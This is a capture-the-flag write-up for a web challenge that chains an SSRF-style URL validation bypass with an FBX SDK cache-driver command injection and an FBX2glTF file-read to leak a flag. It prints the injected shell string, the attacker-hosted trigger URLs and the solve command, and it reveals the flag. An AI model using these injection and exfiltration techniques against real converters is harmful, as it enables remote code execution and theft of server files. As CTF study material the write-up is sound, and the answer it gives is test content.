# pokemon park — Misc (500 pts)

**Flag:** `SEKAI{wh00p5_s0rry_zuck_m4yb3_u_sh0u1d_h4v3_4rch1v3d_th4t_r3p0_1f_u_w3r3nt_g0nn4_m4intain_i7___btw_pl3as3_0p3n_4_t1ck3t_w1th_ur_s0lu7i0n}`

## Challenge

> i figured out how to extract the models and animations out of pokemon go a while back, check out this
> cool app i made with them :D
>
> there's a flag in there too for some reason idk

The handout is a Bun/TypeScript web app serving Pokemon model files and converting FBX uploads to GLB via
`fbx2gltf@0.9.7-p1`. The Docker image includes `/readflag`, owned by root and execute-only for the app
user.

## Recon

The useful backend route is `/api/model?filename=...`. It calls `loadModel(query.filename)`, validates a
normalized path under `/app/models`, then calls `fetch(path)` and passes the fetched bytes to `toGlb()`.
`toGlb()` accepts either an existing GLB (`glTF` magic) or an FBX (`Kaydara FBX Binary` magic), then runs
the packaged `FBX2glTF` converter.

The bug is in the validation/fetch split. Validation looks at the part after the last `file://`, but
`fetch()` reads the original URL. For example:

```text
https://attacker/payload.fbx#file:///app/models/pm0001_00.glb
```

validates as a legitimate model path because of the fragment suffix, while the server fetches attacker
controlled FBX bytes from `https://attacker/payload.fbx`.

The obvious direct read does not work: `/readflag` is execute-only and raw `/readflag` bytes would fail the
GLB/FBX magic gate anyway. A separate FBX2glTF behavior gives a file-read primitive for readable files:
when a texture is a plain external `FbxFileTexture`, FBX2glTF trusts the absolute texture path and embeds
that file as a GLB image bufferView. Removing/detaching embedded `Video` objects from `pm0343_00.fbx`
makes the external texture path win.

## Vulnerability / key insight

The final step is an FBX SDK Maya cache file-driver path, not a heap exploit.

FBX files can contain `Cache` objects and `VertexCacheDeformer` objects. With `CacheFileType=2`, FBX SDK
reads a Maya cache XML descriptor and then opens the associated one-file cache data path. The SDK file
layer has a driver syntax using `@driver:argument`. If the cache data path is:

```text
/tmp/@/bin/sh:;${PWD%app}readflag>${PWD%app}tmp${PWD%app}pkmnflag_<nonce>;#
```

then two things happen:

1. the embedded cache file is extracted under writable `/tmp/@/...`, so path creation succeeds;
2. the SDK driver parser sees the driver name after `@` as `/bin/sh`, verifies it is executable, and
   invokes it through the shell with the suffix as part of the command line.

`${PWD%app}` expands from `/app` to `/`, avoiding literal slash characters in the injected shell command
after the driver prefix. The command writes `/readflag` output to `/tmp/pkmnflag_<nonce>`.

## Exploitation

The exploit is two stage.

### Stage 1 — execute `/readflag` through the cache driver

`writeup/submission/solve/make_cache_exec_payload.py` parses `seed_pm0343_00.fbx`, injects a top-level
`Embedding` block, and adds:

- a `Cache` object with `CacheFileName`, `CacheAbsoluteFileName`, and `CacheFileType=2`;
- a connected `Deformer` object whose class string is exactly `VertexCacheDeformer`;
- embedded files for `<cache-path>.xml` and `<cache-path>.mc`.

The cache path uses a nonce-specific output:

```text
/tmp/@/bin/sh:;${PWD%app}readflag>${PWD%app}tmp${PWD%app}pkmnflag_<nonce>;#
```

Upload the resulting FBX and trigger:

```text
https://files.catbox.moe/<cache>.fbx#file:///app/models/pm0001_00.glb
```

The API returns an ordinary GLB, but the side effect is `/tmp/pkmnflag_<nonce>`.

### Stage 2 — leak the temp file into the returned GLB

`writeup/submission/solve/make_texture_leak2.py` generates the `no_video_aggressive` variant from the same
seed FBX, targeting `/tmp/pkmnflag_<nonce>`. That removes embedded `Video` objects, updates texture
filenames, and leaves FBX2glTF to embed the target file as an image bufferView.

Trigger the second uploaded FBX through the same validation/fetch desync:

```text
https://files.catbox.moe/<leak>.fbx#file:///app/models/pm0001_00.glb
```

The response JSON contains base64 GLB bytes. Searching the GLB for `SEKAI{` recovers the flag.

### Final solve script

The curated driver is `writeup/submission/solve/solve_live.py`. It generates a fresh nonce, creates the
cache payload, uploads it, triggers it, creates the texture-leak payload for `/tmp/<nonce>`, uploads it,
triggers it, and prints the first `SEKAI{...}` string in the returned GLB.

```sh
python3 writeup/submission/solve/solve_live.py https://pokemon-park-3b0e0f40dbcc.instancer.sekai.team
```

Verified output:

```text
SEKAI{wh00p5_s0rry_zuck_m4yb3_u_sh0u1d_h4v3_4rch1v3d_th4t_r3p0_1f_u_w3r3nt_g0nn4_m4intain_i7___btw_pl3as3_0p3n_4_t1ck3t_w1th_ur_s0lu7i0n}
```

The manual live verification before curating the script used nonce `pkmnflag_85bd30d0`; the returned
`model.glb` contained the flag at offset `10244`.

## Flag + lesson

`SEKAI{wh00p5_s0rry_zuck_m4yb3_u_sh0u1d_h4v3_4rch1v3d_th4t_r3p0_1f_u_w3r3nt_g0nn4_m4intain_i7___btw_pl3as3_0p3n_4_t1ck3t_w1th_ur_s0lu7i0n}`

This challenge combines a web validation bug with an obscure native-library feature. The web bug gives
attacker-controlled FBX input to the converter. The first FBX abuses FBX SDK's cache driver syntax to run
`/readflag`, and the second FBX abuses FBX2glTF's external texture embedding to exfiltrate the output.
The reusable lesson is to inspect imported 3D/media SDKs as active parsers with their own file systems,
driver syntaxes, and embedded-resource extraction behavior, not just as passive format decoders.
